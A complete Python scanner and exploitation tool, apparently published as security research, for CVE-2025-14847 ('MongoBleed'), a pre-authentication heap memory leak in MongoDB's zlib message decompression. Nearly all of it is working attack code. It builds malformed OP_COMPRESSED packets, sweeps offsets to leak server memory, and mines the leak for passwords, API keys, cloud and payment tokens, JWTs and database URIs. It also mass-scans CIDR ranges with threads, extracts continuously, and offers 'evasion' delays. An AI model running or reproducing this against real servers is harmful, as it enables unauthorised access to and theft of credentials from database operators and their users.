#!/usr/bin/env python3
"""
MongoBleed - CVE-2025-14847 Scanner and Exploitation Tool

A memory leak vulnerability in MongoDB's zlib message decompression that allows
unauthenticated attackers to extract sensitive data from server heap memory.

Author: Security Research
License: MIT
"""

import argparse
import ipaddress
import socket
import struct
import zlib
import re
import sys
import json
import time
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
from typing import Optional, List, Dict, Tuple, Any

# ANSI color codes
class Colors:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    MAGENTA = '\033[95m'
    CYAN = '\033[96m'
    WHITE = '\033[97m'
    BOLD = '\033[1m'
    RESET = '\033[0m'

# MongoDB Wire Protocol Constants
class OpCode:
    OP_MSG = 2013
    OP_COMPRESSED = 2012
    OP_QUERY = 2004  # Legacy, but useful for version detection

# Compressor IDs
class Compressor:
    NOOP = 0
    SNAPPY = 1
    ZLIB = 2
    ZSTD = 3

# Vulnerable version ranges
VULNERABLE_VERSIONS = {
    '8.2': ('8.2.0', '8.2.2'),
    '8.0': ('8.0.0', '8.0.16'),
    '7.0': ('7.0.0', '7.0.27'),
    '6.0': ('6.0.0', '6.0.26'),
    '5.0': ('5.0.0', '5.0.31'),
    '4.4': ('4.4.0', '4.4.29'),
    '4.2': ('4.2.0', '99.99.99'),  # All versions, EOL
    '4.0': ('4.0.0', '99.99.99'),  # All versions, EOL
    '3.6': ('3.6.0', '99.99.99'),  # All versions, EOL
}

# Credential detection patterns
CREDENTIAL_PATTERNS = [
    (r'password["\']?\s*[:=]\s*["\']?([^"\'>\s,\}]{4,})', 'password'),
    (r'passwd["\']?\s*[:=]\s*["\']?([^"\'>\s,\}]{4,})', 'password'),
    (r'secret["\']?\s*[:=]\s*["\']?([^"\'>\s,\}]{4,})', 'secret'),
    (r'api[_-]?key["\']?\s*[:=]\s*["\']?([A-Za-z0-9_-]{16,})', 'api_key'),
    (r'token["\']?\s*[:=]\s*["\']?([A-Za-z0-9_.-]{16,})', 'token'),
    (r'(mongodb://[^\s"\']+)', 'mongodb_uri'),
    (r'(postgresql://[^\s"\']+)', 'postgres_uri'),
    (r'(redis://[^\s"\']+)', 'redis_uri'),
    (r'Bearer\s+([A-Za-z0-9_.-]+)', 'bearer_token'),
    (r'(eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*)', 'jwt'),
    (r'(sk_live_[A-Za-z0-9]+)', 'stripe_key'),
    (r'(sk-[A-Za-z0-9]{48,})', 'openai_key'),
    (r'(AKIA[A-Z0-9]{16})', 'aws_access_key'),
    (r'(ghp_[A-Za-z0-9]{36})', 'github_token'),
    (r'(xox[baprs]-[A-Za-z0-9-]+)', 'slack_token'),
    (r'FLAG\{([^}]+)\}', 'ctf_flag'),
]


class MongoBleed:
    """MongoDB CVE-2025-14847 Memory Leak Exploit"""

    def __init__(self, host: str, port: int = 27017, timeout: float = 10.0, verbose: bool = False):
        self.host = host
        self.port = port
        self.timeout = timeout
        self.verbose = verbose
        self.socket: Optional[socket.socket] = None
        self.request_id = 1
        self.version: Optional[str] = None
        self.compressors: List[str] = []

    def _log(self, message: str, level: str = 'info'):
        """Log a message with optional verbosity control"""
        if self.verbose or level in ('error', 'success', 'warning'):
            prefix = {
                'info': f'{Colors.BLUE}[*]{Colors.RESET}',
                'success': f'{Colors.GREEN}[+]{Colors.RESET}',
                'error': f'{Colors.RED}[-]{Colors.RESET}',
                'warning': f'{Colors.YELLOW}[!]{Colors.RESET}',
                'debug': f'{Colors.MAGENTA}[D]{Colors.RESET}',
            }.get(level, '[*]')
            print(f'{prefix} {message}')

    def connect(self) -> bool:
        """Establish TCP connection to MongoDB"""
        try:
            self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.socket.settimeout(self.timeout)
            self.socket.connect((self.host, self.port))
            self._log(f'Connected to {self.host}:{self.port}', 'debug')
            return True
        except socket.error as e:
            self._log(f'Connection failed: {e}', 'error')
            return False

    def disconnect(self):
        """Close the connection"""
        if self.socket:
            try:
                self.socket.close()
            except:
                pass
            self.socket = None

    def _get_next_request_id(self) -> int:
        """Get next request ID for wire protocol"""
        self.request_id += 1
        return self.request_id

    def _build_message_header(self, length: int, request_id: int, response_to: int, opcode: int) -> bytes:
        """Build MongoDB wire protocol message header"""
        return struct.pack('<iiii', length, request_id, response_to, opcode)

    def _build_bson_document(self, doc: dict) -> bytes:
        """Build a simple BSON document (minimal implementation)"""
        # This is a simplified BSON encoder for our needs
        elements = b''

        for key, value in doc.items():
            key_bytes = key.encode('utf-8') + b'\x00'

            if isinstance(value, str):
                # String type (0x02)
                value_bytes = value.encode('utf-8') + b'\x00'
                elements += b'\x02' + key_bytes + struct.pack('<i', len(value_bytes)) + value_bytes
            elif isinstance(value, int):
                # Int32 type (0x10)
                elements += b'\x10' + key_bytes + struct.pack('<i', value)
            elif isinstance(value, dict):
                # Embedded document (0x03)
                embedded = self._build_bson_document(value)
                elements += b'\x03' + key_bytes + embedded
            elif isinstance(value, list):
                # Array (0x04) - simplified, treats as document with string indices
                array_doc = {str(i): v for i, v in enumerate(value)}
                embedded = self._build_bson_document(array_doc)
                elements += b'\x04' + key_bytes + embedded

        # Document: length (4 bytes) + elements + null terminator (1 byte)
        doc_bytes = elements + b'\x00'
        return struct.pack('<i', len(doc_bytes) + 4) + doc_bytes

    def _parse_bson_document(self, data: bytes, offset: int = 0) -> Tuple[dict, int]:
        """Parse a BSON document (minimal implementation)"""
        if len(data) < offset + 4:
            return {}, offset

        doc_len = struct.unpack('<i', data[offset:offset+4])[0]
        doc = {}
        pos = offset + 4
        end_pos = offset + doc_len

        while pos < end_pos - 1 and pos < len(data):
            elem_type = data[pos]
            pos += 1

            if elem_type == 0x00:  # End of document
                break

            # Find null-terminated key
            key_end = data.find(b'\x00', pos)
            if key_end == -1 or key_end >= end_pos:
                break
            key = data[pos:key_end].decode('utf-8', errors='replace')
            pos = key_end + 1

            if elem_type == 0x02:  # String
                if pos + 4 > len(data):
                    break
                str_len = struct.unpack('<i', data[pos:pos+4])[0]
                pos += 4
                if pos + str_len > len(data):
                    break
                value = data[pos:pos+str_len-1].decode('utf-8', errors='replace')
                pos += str_len
                doc[key] = value
            elif elem_type == 0x10:  # Int32
                if pos + 4 > len(data):
                    break
                value = struct.unpack('<i', data[pos:pos+4])[0]
                pos += 4
                doc[key] = value
            elif elem_type == 0x12:  # Int64
                if pos + 8 > len(data):
                    break
                value = struct.unpack('<q', data[pos:pos+8])[0]
                pos += 8
                doc[key] = value
            elif elem_type == 0x01:  # Double
                if pos + 8 > len(data):
                    break
                value = struct.unpack('<d', data[pos:pos+8])[0]
                pos += 8
                doc[key] = value
            elif elem_type == 0x08:  # Boolean
                if pos >= len(data):
                    break
                value = data[pos] != 0
                pos += 1
                doc[key] = value
            elif elem_type == 0x03:  # Embedded document
                if pos + 4 > len(data):
                    break
                nested_len = struct.unpack('<i', data[pos:pos+4])[0]
                nested_doc, _ = self._parse_bson_document(data, pos)
                pos += nested_len
                doc[key] = nested_doc
            elif elem_type == 0x04:  # Array
                if pos + 4 > len(data):
                    break
                array_len = struct.unpack('<i', data[pos:pos+4])[0]
                nested_doc, _ = self._parse_bson_document(data, pos)
                pos += array_len
                # Convert dict with string keys "0", "1", etc. to list
                doc[key] = [nested_doc[k] for k in sorted(nested_doc.keys(), key=lambda x: int(x) if x.isdigit() else 0)]
            elif elem_type == 0x07:  # ObjectId (12 bytes)
                if pos + 12 > len(data):
                    break
                pos += 12
            elif elem_type == 0x09:  # UTC datetime (int64)
                if pos + 8 > len(data):
                    break
                pos += 8
            elif elem_type == 0x0A:  # Null
                doc[key] = None
            else:
                # Skip unknown types by breaking
                self._log(f'Unknown BSON type: {elem_type} at pos {pos}', 'debug')
                break

        return doc, offset + doc_len

    def _send_op_msg(self, document: dict) -> Optional[bytes]:
        """Send an OP_MSG and receive response"""
        if not self.socket:
            return None

        # Build BSON document
        bson_doc = self._build_bson_document(document)

        # OP_MSG structure:
        # - flagBits (4 bytes)
        # - sections (payload kind + BSON)
        flag_bits = struct.pack('<I', 0)  # No flags
        section = b'\x00' + bson_doc  # Kind 0 (body) + BSON document

        # Build complete message
        request_id = self._get_next_request_id()
        payload = flag_bits + section
        header = self._build_message_header(
            16 + len(payload),  # header (16) + payload
            request_id,
            0,
            OpCode.OP_MSG
        )

        try:
            self.socket.sendall(header + payload)

            # Receive response header
            resp_header = self.socket.recv(16)
            if len(resp_header) < 16:
                return None

            resp_len, resp_req_id, resp_to, resp_opcode = struct.unpack('<iiii', resp_header)

            # Receive rest of response
            remaining = resp_len - 16
            response = b''
            while len(response) < remaining:
                chunk = self.socket.recv(min(4096, remaining - len(response)))
                if not chunk:
                    break
                response += chunk

            return response

        except socket.error as e:
            self._log(f'Socket error: {e}', 'error')
            return None

    def get_version(self) -> Optional[str]:
        """Get MongoDB server version using isMaster/hello command"""
        if not self.connect():
            return None

        try:
            # Try hello command first (MongoDB 5.0+)
            response = self._send_op_msg({
                'hello': 1,
                '$db': 'admin'
            })

            if response:
                # Skip flag bits (4 bytes) and section kind (1 byte)
                if len(response) > 5:
                    doc, _ = self._parse_bson_document(response, 5)
                    if 'maxWireVersion' in doc:
                        # Extract version from buildInfo
                        self.compressors = doc.get('compression', [])

            # Get actual version from buildInfo
            response = self._send_op_msg({
                'buildInfo': 1,
                '$db': 'admin'
            })

            if response and len(response) > 5:
                doc, _ = self._parse_bson_document(response, 5)
                self.version = doc.get('version')
                return self.version

        finally:
            self.disconnect()

        return None

    def detect_compression(self) -> List[str]:
        """Detect supported compression methods"""
        if not self.connect():
            return []

        try:
            # Request compression negotiation with the server
            # The server responds with which compressors it supports
            response = self._send_op_msg({
                'hello': 1,
                'compression': ['zlib', 'snappy', 'zstd'],
                '$db': 'admin'
            })

            if response and len(response) > 5:
                doc, _ = self._parse_bson_document(response, 5)
                # The server returns 'compression' array with supported compressors
                self.compressors = doc.get('compression', [])

                # If compression not in response, try isMaster for older versions
                if not self.compressors:
                    self.disconnect()
                    if self.connect():
                        response = self._send_op_msg({
                            'isMaster': 1,
                            'compression': ['zlib', 'snappy', 'zstd'],
                            '$db': 'admin'
                        })
                        if response and len(response) > 5:
                            doc, _ = self._parse_bson_document(response, 5)
                            self.compressors = doc.get('compression', [])

                return self.compressors

        finally:
            self.disconnect()

        return []

    def is_vulnerable(self) -> Tuple[bool, str]:
        """Check if the server is vulnerable to CVE-2025-14847"""
        if not self.version:
            self.get_version()

        if not self.version:
            return False, 'Could not determine version'

        # Check if zlib is enabled
        if not self.compressors:
            self.detect_compression()

        if 'zlib' not in self.compressors:
            return False, f'Version {self.version} - zlib compression not enabled'

        # Parse version
        try:
            parts = self.version.split('.')
            major_minor = f'{parts[0]}.{parts[1]}'

            if major_minor in VULNERABLE_VERSIONS:
                min_ver, max_ver = VULNERABLE_VERSIONS[major_minor]
                if self._compare_versions(self.version, min_ver) >= 0 and \
                   self._compare_versions(self.version, max_ver) <= 0:
                    return True, f'Version {self.version} is VULNERABLE (zlib enabled)'

            return False, f'Version {self.version} is not in vulnerable range'

        except Exception as e:
            return False, f'Version parsing error: {e}'

    def _compare_versions(self, v1: str, v2: str) -> int:
        """Compare two version strings"""
        def normalize(v):
            return [int(x) for x in re.sub(r'[^0-9.]', '', v).split('.')]

        n1, n2 = normalize(v1), normalize(v2)
        for a, b in zip(n1, n2):
            if a < b:
                return -1
            if a > b:
                return 1
        return len(n1) - len(n2)

    def _build_exploit_payload(self, doc_len: int) -> bytes:
        """
        Build the MongoBleed exploit payload.

        CVE-2025-14847 exploits a bug in message_compressor_zlib.cpp where
        the function returns outputLen (allocated buffer size) instead of
        stream.total_out (actual decompressed size).

        The attack:
        1. Create BSON with INFLATED document length (doc_len)
        2. Actual content is minimal (int32 a=1)
        3. Send OP_COMPRESSED with buffer_size = doc_len + 500
        4. Server allocates large buffer, decompresses small data
        5. BUG: Returns allocated size, not actual decompressed size
        6. BSON parser reads doc_len bytes, hitting heap garbage
        7. Error response leaks field names from garbage memory

        Args:
            doc_len: The falsified BSON document length
        """
        # Minimal BSON content - int32 field "a" = 1
        # This is only 8 bytes: type(1) + name(2) + value(4) + term(1)
        content = b'\x10a\x00\x01\x00\x00\x00'  # int32 a=1

        # Build BSON with INFLATED length
        # We claim doc_len bytes, but actual content is ~13 bytes
        bson = struct.pack('<i', doc_len) + content

        # Wrap in OP_MSG (flagBits + section)
        op_msg = struct.pack('<I', 0) + b'\x00' + bson

        # Compress with zlib
        compressed = zlib.compress(op_msg)

        # Build OP_COMPRESSED
        # buffer_size = doc_len + 500 triggers the bug
        buffer_size = doc_len + 500

        op_compressed_payload = struct.pack('<I', OpCode.OP_MSG)  # originalOpcode (unsigned)
        op_compressed_payload += struct.pack('<i', buffer_size)   # uncompressedSize
        op_compressed_payload += struct.pack('B', Compressor.ZLIB)  # compressorId
        op_compressed_payload += compressed

        return op_compressed_payload

    def _decompress_response(self, response: bytes) -> bytes:
        """Decompress OP_COMPRESSED response if needed"""
        if len(response) < 25:
            return response

        # Parse message header
        opcode = struct.unpack('<i', response[12:16])[0]

        if opcode == OpCode.OP_COMPRESSED:
            try:
                # Skip to compressed data (header 16 + originalOpcode 4 + uncompSize 4 + compId 1)
                compressed_data = response[25:]
                decompressed = zlib.decompress(compressed_data)
                return decompressed
            except Exception as e:
                self._log(f'Decompress error: {e}', 'debug')
                return response

        return response[16:]  # Skip header for non-compressed

    def _extract_leaked_data(self, response: bytes) -> List[bytes]:
        """
        Extract leaked memory from MongoDB error responses.
        The leak appears in "field name 'X'" patterns where X contains heap data,
        and also in "type X" patterns from unrecognized BSON types.
        """
        if len(response) < 25:
            return []

        # Decompress response
        try:
            msg_len = struct.unpack('<I', response[:4])[0]
            if struct.unpack('<I', response[12:16])[0] == OpCode.OP_COMPRESSED:
                raw = zlib.decompress(response[25:msg_len])
            else:
                raw = response[16:msg_len]
        except:
            return []

        leaks = []

        # Field names from BSON errors (primary leak vector)
        for match in re.finditer(rb"field name '([^']*)'", raw):
            data = match.group(1)
            # Filter out expected/common field names
            if data and data not in [b'?', b'a', b'$db', b'ping']:
                leaks.append(data)

        # Type bytes from unrecognized type errors (secondary leak vector)
        for match in re.finditer(rb"type (\d+)", raw):
            leaks.append(bytes([int(match.group(1)) & 0xFF]))

        return leaks

    def _probe_offset(self, doc_len: int) -> List[bytes]:
        """
        Send a single probe at a specific offset and return any leaked data.

        Args:
            doc_len: The falsified document length to probe

        Returns:
            List of leaked byte fragments
        """
        try:
            # Create new socket for each probe (like original PoC)
            sock = socket.socket()
            sock.settimeout(2)
            sock.connect((self.host, self.port))

            # Build exploit payload
            payload = self._build_exploit_payload(doc_len)

            # Build message header (matches original PoC format)
            header = struct.pack('<IIII', 16 + len(payload), 1, 0, OpCode.OP_COMPRESSED)

            # Send exploit
            sock.sendall(header + payload)

            # Receive response (complete message)
            response = b''
            while len(response) < 4 or len(response) < struct.unpack('<I', response[:4])[0]:
                chunk = sock.recv(4096)
                if not chunk:
                    break
                response += chunk

            sock.close()

            # Extract leaked data
            return self._extract_leaked_data(response)

        except Exception as e:
            self._log(f'Probe error at offset {doc_len}: {e}', 'debug')
            return []

    def extract_memory(self, min_offset: int = 20, max_offset: int = 8192) -> List[bytes]:
        """
        Extract memory from the MongoDB server using the MongoBleed vulnerability.

        Scans through offsets from min_offset to max_offset, probing each one
        for leaked memory. Each offset probes a different memory region.

        Args:
            min_offset: Minimum document length to probe (default: 20)
            max_offset: Maximum document length to probe (default: 8192)

        Returns:
            List of unique extracted memory fragments
        """
        all_leaked = bytearray()
        unique_leaks = set()

        self._log(f'Scanning offsets {min_offset} to {max_offset}...', 'info')

        for offset in range(min_offset, max_offset + 1):
            leaks = self._probe_offset(offset)

            for data in leaks:
                if data not in unique_leaks:
                    unique_leaks.add(data)
                    all_leaked.extend(data)

                    # Show interesting leaks (> 10 bytes)
                    if len(data) > 10:
                        preview = data[:80].decode('utf-8', errors='replace')
                        self._log(f'Offset {offset}: len={len(data)}: {preview}', 'success')

            # Progress indicator every 1000 offsets
            if offset % 1000 == 0 and offset > min_offset:
                self._log(f'Progress: {offset}/{max_offset} offsets, {len(all_leaked)} bytes leaked', 'info')

        self._log(f'Scan complete: {len(unique_leaks)} unique fragments, {len(all_leaked)} total bytes', 'success')

        # Return as list containing the combined data
        return [bytes(all_leaked)] if all_leaked else []

    def parse_credentials(self, data: bytes) -> List[Dict[str, str]]:
        """Parse extracted memory for credentials and sensitive data"""
        findings = []
        text = data.decode('utf-8', errors='replace')

        for pattern, cred_type in CREDENTIAL_PATTERNS:
            matches = re.finditer(pattern, text, re.IGNORECASE)
            for match in matches:
                value = match.group(1) if match.lastindex else match.group(0)
                # Filter out false positives
                if len(value) >= 4 and not value.isspace():
                    findings.append({
                        'type': cred_type,
                        'value': value,
                        'context': text[max(0, match.start()-20):match.end()+20]
                    })

        return findings

    def extract_strings(self, data: bytes, min_length: int = 6) -> List[str]:
        """Extract printable strings from memory dump"""
        strings = []
        current = ''

        for byte in data:
            if 32 <= byte <= 126:  # Printable ASCII
                current += chr(byte)
            else:
                if len(current) >= min_length:
                    strings.append(current)
                current = ''

        if len(current) >= min_length:
            strings.append(current)

        return strings

    def hexdump(self, data: bytes, bytes_per_line: int = 16) -> str:
        """Generate hexdump output"""
        lines = []
        for i in range(0, len(data), bytes_per_line):
            chunk = data[i:i+bytes_per_line]
            hex_part = ' '.join(f'{b:02x}' for b in chunk)
            ascii_part = ''.join(chr(b) if 32 <= b <= 126 else '.' for b in chunk)
            lines.append(f'{i:08x}  {hex_part:<{bytes_per_line*3}}  {ascii_part}')
        return '\n'.join(lines)


def expand_targets(target: str) -> List[str]:
    """Expand a target string into a list of host:port entries.

    Supports individual hosts, host:port pairs, and CIDR notation
    (e.g. 192.168.1.0/24, 10.0.0.0/16, 10.0.0.0/24:27018).
    """
    # Check for CIDR notation: may optionally include :port suffix
    port_suffix = ''
    cidr = target
    if '/' in target:
        # Handle CIDR:port like 192.168.1.0/24:27018
        parts = target.rsplit(':', 1)
        if len(parts) == 2 and '/' in parts[0]:
            cidr = parts[0]
            port_suffix = f':{parts[1]}'
        try:
            network = ipaddress.ip_network(cidr, strict=False)
            # Only expand if it's actually a network (has / notation)
            return [f'{host}{port_suffix}' for host in network.hosts()]
        except ValueError:
            pass
    return [target]


def scan_target(target: str, args: argparse.Namespace) -> Dict[str, Any]:
    """Scan a single target"""
    result = {
        'target': target,
        'timestamp': datetime.now().isoformat(),
        'vulnerable': False,
        'version': None,
        'compressors': [],
        'error': None,
        'extracted_bytes': 0,
        'credentials': []
    }

    try:
        # Parse target
        if ':' in target:
            host, port = target.rsplit(':', 1)
            port = int(port)
        else:
            host, port = target, 27017

        mb = MongoBleed(host, port, timeout=args.timeout, verbose=args.verbose)

        # Get version
        version = mb.get_version()
        result['version'] = version

        # Detect compression
        compressors = mb.detect_compression()
        result['compressors'] = compressors

        # Check vulnerability
        if args.detect or args.safe:
            vulnerable, message = mb.is_vulnerable()
            result['vulnerable'] = vulnerable
            result['message'] = message

            if not args.quiet:
                if vulnerable:
                    print(f'{Colors.RED}[VULNERABLE]{Colors.RESET} {target} - {message}')
                else:
                    print(f'{Colors.GREEN}[SAFE]{Colors.RESET} {target} - {message}')

        # Extract memory if requested and target is vulnerable
        if args.extract and not args.safe:
            vulnerable, _ = mb.is_vulnerable()
            if vulnerable or args.force:
                if not args.quiet:
                    print(f'{Colors.CYAN}[*] Extracting memory via offset scanning...{Colors.RESET}')

                # Use new offset-scanning exploit
                extracted = mb.extract_memory(
                    min_offset=args.min_offset,
                    max_offset=args.max_offset
                )

                total_bytes = sum(len(chunk) for chunk in extracted)
                result['extracted_bytes'] = total_bytes
                result['fragments'] = len(extracted)

                # Parse for credentials if requested
                if args.credentials or args.tokens:
                    for chunk in extracted:
                        creds = mb.parse_credentials(chunk)
                        result['credentials'].extend(creds)

                # Display results
                if not args.quiet:
                    if extracted:
                        print(f'\n{Colors.GREEN}[+] Extracted {len(extracted)} fragments ({total_bytes} bytes){Colors.RESET}\n')
                    for chunk in extracted:
                        if args.hexdump:
                            print(mb.hexdump(chunk))
                        elif args.strings:
                            for s in mb.extract_strings(chunk):
                                print(s)
                        else:
                            # Try to display as text
                            print(chunk.decode('utf-8', errors='replace'))

                    if result['credentials']:
                        print(f'\n{Colors.YELLOW}[!] Found {len(result["credentials"])} potential credentials:{Colors.RESET}')
                        for cred in result['credentials']:
                            print(f'  {Colors.RED}{cred["type"]}{Colors.RESET}: {cred["value"]}')

    except Exception as e:
        result['error'] = str(e)
        if not args.quiet:
            print(f'{Colors.RED}[ERROR]{Colors.RESET} {target} - {e}')

    return result


def main():
    parser = argparse.ArgumentParser(
        description='MongoBleed - CVE-2025-14847 Scanner and Exploitation Tool',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
Examples:
  %(prog)s -t localhost:27017 --detect                # Detect vulnerability
  %(prog)s -t 192.168.1.0/24 --detect                # Scan a /24 subnet
  %(prog)s -t 10.0.0.0/24:27018 --detect             # CIDR with custom port
  %(prog)s -t target:27017 -e                         # Extract memory (offsets 20-8192)
  %(prog)s -t target:27017 -e --min-offset 20 --max-offset 500  # Custom range
  %(prog)s -t target:27017 -e --credentials           # Extract and parse credentials
  %(prog)s -T targets.txt --detect -o results.json    # Batch scan (CIDR in file supported)
  %(prog)s -t target:27017 --continuous               # Continuous extraction
        '''
    )

    # Target options
    target_group = parser.add_argument_group('Target')
    target_group.add_argument('-t', '--target', help='Target MongoDB host:port')
    target_group.add_argument('-T', '--targets', help='File with target list')

    # Detection options
    detect_group = parser.add_argument_group('Detection')
    detect_group.add_argument('--detect', action='store_true', help='Detect if target is vulnerable (default action)')
    detect_group.add_argument('--version', action='store_true', help='Show MongoDB version')
    detect_group.add_argument('-s', '--safe', action='store_true', help='Safe mode - detection only, no exploitation')

    # Exploitation options
    exploit_group = parser.add_argument_group('Exploitation')
    exploit_group.add_argument('-e', '--extract', action='store_true', help='Extract memory via offset scanning')
    exploit_group.add_argument('--min-offset', type=int, default=20, help='Minimum offset to probe (default: 20)')
    exploit_group.add_argument('--max-offset', type=int, default=8192, help='Maximum offset to probe (default: 8192)')
    exploit_group.add_argument('--continuous', action='store_true', help='Continuous extraction mode')
    exploit_group.add_argument('--force', action='store_true', help='Force extraction even if version check fails')

    # Analysis options
    analysis_group = parser.add_argument_group('Analysis')
    analysis_group.add_argument('--credentials', action='store_true', help='Parse for credentials')
    analysis_group.add_argument('--tokens', action='store_true', help='Parse for tokens')
    analysis_group.add_argument('--strings', action='store_true', help='Extract printable strings')
    analysis_group.add_argument('--hexdump', action='store_true', help='Display hexdump')

    # Evasion options
    evasion_group = parser.add_argument_group('Evasion')
    evasion_group.add_argument('--delay', type=int, default=0, help='Delay between requests (ms)')
    evasion_group.add_argument('--jitter', action='store_true', help='Random delay jitter')

    # Output options
    output_group = parser.add_argument_group('Output')
    output_group.add_argument('-o', '--output', help='Output file (JSON)')
    output_group.add_argument('-v', '--verbose', action='store_true', help='Verbose output')
    output_group.add_argument('-q', '--quiet', action='store_true', help='Quiet mode')
    output_group.add_argument('--json', action='store_true', help='JSON output')
    output_group.add_argument('--no-color', action='store_true', help='Disable colors')

    # Connection options
    conn_group = parser.add_argument_group('Connection')
    conn_group.add_argument('--timeout', type=float, default=10.0, help='Connection timeout (default: 10)')
    conn_group.add_argument('-j', '--threads', type=int, default=10, help='Number of threads for batch scanning')

    args = parser.parse_args()

    # Disable colors if requested
    if args.no_color:
        for attr in dir(Colors):
            if not attr.startswith('_'):
                setattr(Colors, attr, '')

    # Banner
    if not args.quiet and not args.json:
        print(f'''
{Colors.RED}╔╦╗┌─┐┌┐┌┌─┐┌─┐╔╗ ┬  ┌─┐┌─┐┌┬┐{Colors.RESET}
{Colors.RED}║║║│ │││││ ┬│ │╠╩╗│  ├┤ ├┤  ││{Colors.RESET}
{Colors.RED}╩ ╩└─┘┘└┘└─┘└─┘╚═╝┴─┘└─┘└─┘─┴┘{Colors.RESET}
{Colors.CYAN}CVE-2025-14847 Scanner & Exploit{Colors.RESET}
''')

    # Validate arguments
    if not args.target and not args.targets:
        parser.error('Either -t/--target or -T/--targets is required')

    # Build target list (expand CIDR ranges)
    targets = []
    if args.target:
        targets.extend(expand_targets(args.target))
    if args.targets:
        try:
            with open(args.targets) as f:
                for line in f:
                    line = line.strip()
                    if line and not line.startswith('#'):
                        targets.extend(expand_targets(line))
        except Exception as e:
            print(f'{Colors.RED}[ERROR]{Colors.RESET} Failed to read targets file: {e}')
            sys.exit(1)

    if not args.quiet and not args.json and len(targets) > 1:
        print(f'{Colors.BLUE}[*]{Colors.RESET} {len(targets)} targets after CIDR expansion')

    # Default to detect if no action specified
    if not any([args.detect, args.extract, args.version, args.continuous]):
        args.detect = True

    results = []

    # Continuous mode
    if args.continuous:
        if len(targets) != 1:
            print(f'{Colors.RED}[ERROR]{Colors.RESET} Continuous mode requires exactly one target')
            sys.exit(1)

        args.extract = True
        print(f'{Colors.YELLOW}[!] Continuous extraction mode - Press Ctrl+C to stop{Colors.RESET}')

        try:
            round_num = 0
            while True:
                round_num += 1
                result = scan_target(targets[0], args)
                results.append(result)

                if args.delay:
                    delay = args.delay / 1000.0
                    if args.jitter:
                        import random
                        delay *= random.uniform(0.5, 1.5)
                    time.sleep(delay)

        except KeyboardInterrupt:
            print(f'\n{Colors.YELLOW}[!] Stopped after {round_num} rounds{Colors.RESET}')

    # Single target or batch mode
    elif len(targets) == 1:
        result = scan_target(targets[0], args)
        results.append(result)

    else:
        # Batch mode with threading
        print(f'{Colors.BLUE}[*]{Colors.RESET} Scanning {len(targets)} targets with {args.threads} threads...')

        with ThreadPoolExecutor(max_workers=args.threads) as executor:
            futures = {executor.submit(scan_target, target, args): target for target in targets}

            for future in as_completed(futures):
                result = future.result()
                results.append(result)

    # Output results
    if args.output:
        with open(args.output, 'w') as f:
            json.dump(results, f, indent=2, default=str)
        print(f'{Colors.GREEN}[+]{Colors.RESET} Results saved to {args.output}')

    if args.json:
        print(json.dumps(results, indent=2, default=str))

    # Summary
    if not args.quiet and not args.json and len(results) > 1:
        vulnerable = sum(1 for r in results if r.get('vulnerable'))
        print(f'\n{Colors.BLUE}[*]{Colors.RESET} Summary: {vulnerable}/{len(results)} targets vulnerable')


if __name__ == '__main__':
    main()
